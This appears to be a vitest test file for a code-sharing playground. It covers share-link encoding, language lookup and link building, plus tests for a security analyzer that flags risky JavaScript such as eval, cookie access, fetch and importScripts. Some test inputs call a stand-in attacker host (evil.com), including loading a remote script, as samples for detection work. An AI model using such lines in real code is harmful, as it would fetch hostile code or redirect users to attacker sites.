import { describe, it, expect } from 'vitest';
import { encodeShareCode, decodeShareCode, linkLanguage, linkTo } from '../share';
import { analyzeCode } from '../../engines/js/security';
import { branding } from '../../config/branding';

describe('linkLanguage (#55)', () => {
  it("is the build's language for a legacy link without one, and the one a link names when this build runs it", () => {
    expect(linkLanguage(undefined)).toBe(branding.languageId);
    expect(linkLanguage(branding.languageId)).toBe(branding.languageId);
  });

  it("is null for a name Object.prototype has, or a language this build doesn't run", () => {
    for (const lang of ['constructor', '__proto__', 'toString', 'valueOf', 'cobol', '']) {
      expect(linkLanguage(lang), lang).toBeNull();
    }
    // tests run the JS build
    expect(linkLanguage('py')).toBeNull();
    expect(linkLanguage('java')).toBeNull();
  });
});

describe('encodeShareCode / decodeShareCode', () => {
  it('round-trips code correctly, with no input', () => {
    const code = 'let x = 1;\nconsole.log(x);';
    expect(decodeShareCode(encodeShareCode(code))).toEqual({ code, stdin: '' });
  });

  it('trims whitespace before encoding', () => {
    const code = '  let x = 1;  \n';
    expect(decodeShareCode(encodeShareCode(code))?.code).toBe(code.trim());
  });

  it('writes a program without input as v1, as links always were', () => {
    expect(encodeShareCode('let x = 1;')).toMatch(/^v1~/);
    expect(encodeShareCode('let x = 1;', '')).toBe(encodeShareCode('let x = 1;'));
  });

  it("carries the stdin panel's text, exactly, in a v2 link (#59)", () => {
    const code = 'import java.util.*;\npublic class Main { }';
    const stdin = '5 7\n  Ada Lovelace  \n\n';
    const encoded = encodeShareCode(code, stdin);
    expect(encoded).toMatch(/^v2~/);
    expect(decodeShareCode(encoded)).toEqual({ code, stdin });
  });

  it('still opens the links made before #59: v1 and legacy ones, with no input', async () => {
    const { compressToEncodedURIComponent } = await import('lz-string');
    expect(decodeShareCode(`v1~${compressToEncodedURIComponent('print(1)')}`)).toEqual({ code: 'print(1)', stdin: '' });
    expect(decodeShareCode(compressToEncodedURIComponent('let x = 1;'))).toEqual({ code: 'let x = 1;', stdin: '' });
  });

  it("refuses a v2 link whose payload isn't a program", async () => {
    const { compressToEncodedURIComponent } = await import('lz-string');
    const v2 = (payload: string) => `v2~${compressToEncodedURIComponent(payload)}`;
    expect(decodeShareCode(v2('not json'))).toBeNull();
    expect(decodeShareCode(v2('null'))).toBeNull();
    expect(decodeShareCode(v2('{"code": 5}'))).toBeNull();
    expect(decodeShareCode(v2('{"code": "x", "stdin": 7}'))).toBeNull();
    expect(decodeShareCode(v2('{"code": "x"}'))).toEqual({ code: 'x', stdin: '' });
  });

  it('returns null for unknown version', () => {
    expect(decodeShareCode('v999~garbage')).toBeNull();
  });

  it('handles garbled input gracefully', () => {
    // lz-string may return null, empty string, or garbage for invalid data: it doesn't throw.
    const decoded = decodeShareCode('v1~!!!invalid!!!');
    expect(decoded === null || typeof decoded.code === 'string').toBe(true);
    expect(() => decodeShareCode('v2~!!!invalid!!!')).not.toThrow();
  });

  it('handles empty string encoding', () => {
    expect(decodeShareCode(encodeShareCode(''))).toEqual({ code: '', stdin: '' });
  });

  it('handles code with special characters', () => {
    const code = 'let x = "hello & world <script>";';
    expect(decodeShareCode(encodeShareCode(code))?.code).toBe(code);
  });
});

describe('linkTo (#126)', () => {
  const program = { language: 'java' as const, code: 'int x = 1;', stdin: '5', hideFunctions: false };

  it('links to the program, its input and its language', () => {
    const link = linkTo('share', program);
    expect(link).toMatch(/^#\/share\/java\/v2~[\w+$-]+$/);
    expect(decodeShareCode(link.split('/')[3])).toEqual({ code: 'int x = 1;', stdin: '5' });
    expect(linkTo('embed', program)).toBe(link.replace('/share/', '/embed/'));
  });

  it('says when functions are hidden, as both pages read it', () => {
    const link = linkTo('share', { ...program, hideFunctions: true });
    expect(new URLSearchParams(link.slice(link.indexOf('?'))).get('hf')).toBe('1');
  });
});

describe('analyzeCode', () => {
  it('returns empty array for clean code', () => {
    const flags = analyzeCode('let x = 1;\nconsole.log(x);');
    expect(flags).toEqual([]);
  });

  it('flags fetch calls', () => {
    const flags = analyzeCode('fetch("https://example.com")');
    expect(flags.length).toBe(1);
    expect(flags[0].level).toBe('warning');
    expect(flags[0].message).toContain('fetch');
  });

  it('flags eval usage', () => {
    const flags = analyzeCode('eval("alert(1)")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('eval');
  });

  it('flags XMLHttpRequest', () => {
    const flags = analyzeCode('new XMLHttpRequest()');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('XMLHttpRequest');
  });

  it('flags WebSocket', () => {
    const flags = analyzeCode('new WebSocket("ws://localhost")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('WebSocket');
  });

  it('flags document.cookie access', () => {
    const flags = analyzeCode('let c = document.cookie;');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('cookie');
  });

  it('flags localStorage', () => {
    const flags = analyzeCode('localStorage.setItem("key", "val")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('localStorage');
  });

  it('flags new Function constructor', () => {
    const flags = analyzeCode('new Function("return 1")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('Function constructor');
  });

  it('flags location navigation', () => {
    const flags = analyzeCode('location.href = "http://evil.com"');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('navigate');
  });

  it('flags window.open', () => {
    const flags = analyzeCode('window.open("http://example.com")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('window');
  });

  it('flags importScripts', () => {
    const flags = analyzeCode('importScripts("http://evil.com/script.js")');
    expect(flags.length).toBe(1);
    expect(flags[0].message).toContain('import');
  });

  it('detects multiple suspicious patterns', () => {
    const flags = analyzeCode('fetch("url"); eval("code");');
    expect(flags.length).toBe(2);
  });
});
